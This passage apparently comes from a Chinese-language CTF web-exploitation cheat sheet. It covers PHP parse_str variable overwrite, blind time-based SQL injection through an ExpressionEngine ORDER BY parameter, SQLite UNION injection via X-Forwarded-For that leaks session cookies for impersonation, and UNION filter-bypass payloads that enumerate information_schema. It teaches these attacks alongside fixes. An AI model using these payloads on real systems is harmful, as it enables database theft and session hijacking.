# Set the target variable directly from the query string
curl "http://target/auth.php?action=auth&password=anything&hashed_password=$(php -r 'echo md5("anything");')"
```

**关键洞察：** `parse_str()` 和 `extract()` 是 register_globals 风格的原语：客户端发送的任何参数都会成为 PHP 变量，可能遮蔽开发者原本认为是局部的逻辑。修复方式始终是使用双参数形式。审计 PHP 时，用 `parse_str\(\s*\$[^,]*\)` 搜索没有逗号的调用。

**参考：** TokyoWesterns CTF 4th 2018 — SimpleAuth, writeup 11034

---

## ExpressionEngine FileManager ORDER BY 排序键 SQLi（35C3 2018）

**模式：** ExpressionEngine 的文件管理器端点从客户端接收 `tbl_sort` 数组，并把每个 `[column, direction]` 对直接传给 `$db->order_by($key, $val)`。列名未经白名单就拼接进 SQL，因此攻击者控制了一个 `ORDER BY` 表达式。

```http
POST /cp/tbl_sort[0][]=(select if(substr(user_password,1,1)='a',sleep(5),0) from exp_members) tbl_sort[0][]=ASC
```

在排序表达式中使用 `sleep()` / `benchmark()`，对管理员密码哈希运行盲注计时 oracle。

**关键洞察：** 任何允许客户端选择排序列的 ORM 都必须对它们做白名单。因为 `ORDER BY` 子查询很少被专注于 `SELECT`/`UNION` 关键字的 WAF 捕获，这种攻击尤其棘手。

**参考：** 35C3 CTF 2018 — ExpressionEngine filemanager SQLi, writeup 12880

---

## 经由 X-Forwarded-For 的 SQLite UNION 配合 PHPSESSID oracle（NCSC 2019）

**模式：** 会话初始化器会构建 `SELECT ... FROM nxf8_sessions WHERE ip_address = '<X-Forwarded-For>'`，并把结果行复制进 `PHPSESSID` cookie。UNION 行最后一列的值会成为 cookie —— 一个免费的一次性外带通道。错误消息 `unrecognized token` 揭示了 SQLite；用 `sqlite_master` 进行枚举。

```bash
# Discover column count (4 columns in this table)
curl -i http://target/ -H "X-Forwarded-For: pwnd' union select null,null,null,null from nxf8_users where '1'='1"

# Leak table definitions from sqlite_master
curl -i http://target/ -H "X-Forwarded-For: pwnd' union select null,null,null,sql from sqlite_master where tbl_name='nxf8_users' and type='table"

# Exfiltrate a specific row (session_id for user 5)
curl -i http://target/ -H "X-Forwarded-For: pwnd' union select null,null,null,session_id from nxf8_sessions where user_id=5 and '1'='1"
# -> Set-Cookie: PHPSESSID=<leaked value>
```
用 `null` 列填充直到 UNION 匹配；把目标表达式放在其值会反映到 cookie 中的那一列。把泄露的 `session_id` 复用作你自己的 `PHPSESSID`，即可冒充目标用户（例如 Maria）。

**关键洞察：** 会话 ID 生成逻辑常包含未净化的 HTTP 头（`X-Forwarded-For`、`Client-IP`、`True-Client-IP`）。被反射的行成为免费的 oracle：无需基于错误或基于时间的推断。SQLite 专属的 UNION 使用 `null` 填充和 `sqlite_master(type,name,tbl_name,sql)` 进行模式枚举（没有 `information_schema`）。

**参考：** Quals Saudi and Oman National Cyber Security CTF 2019 — Maria, writeup 13236

---

## 引号相邻的 UNION 关键字过滤绕过（TAMUctf 2019）

**模式：** 应用拦截 `UNION` 一词，但天真地查找 `" UNION "`（空格分隔）。SQL 词法分析器把闭合引号视为 token 边界，因此在字符串字面量闭合后，`'UNION` 仍会被解析为关键字 `UNION`。把 `UNION` 紧贴闭合引号放置，就能滑过字符串过滤器，同时解析器仍然接受它。

```sql
-- Original: SELECT items FROM Search WHERE items='<input>';
-- Blocked (filter sees " UNION "):
aggies' UNION SELECT 1; #

-- Bypass (no space before UNION — filter sees "UNION" embedded in word "aggies'UNION"):
aggies'UNION SELECT 1; #

-- Drop the string prefix entirely:
'UNION SELECT @@VERSION #
'UNION ALL SELECT GROUP_CONCAT(table_schema) FROM information_schema.tables WHERE table_schema!='information_schema' #
'UNION ALL SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema!='information_schema' #
'UNION ALL SELECT grantee FROM information_schema.user_privileges #
```

**关键洞察：** 天真的黑名单查找以空白分隔的关键字，但 SQL 词法分析器容忍紧邻引号的 token —— 闭合的 `'` 对解析器而言是隐式空白。同样的技巧也适用于 `/*!50000UNION*/`、制表符/换行（`%09`、`%0a`）、括号（`UNION(SELECT...)`）和注释块（`UNION/**/SELECT`）。另外可探测 `information_schema.user_privileges` 的 `grantee` 列 —— CTF 作者常把 flag 藏为特权用户的名称。

**参考：** TAMUctf 2019 — Bird Box Challenge, writeup 13860

---
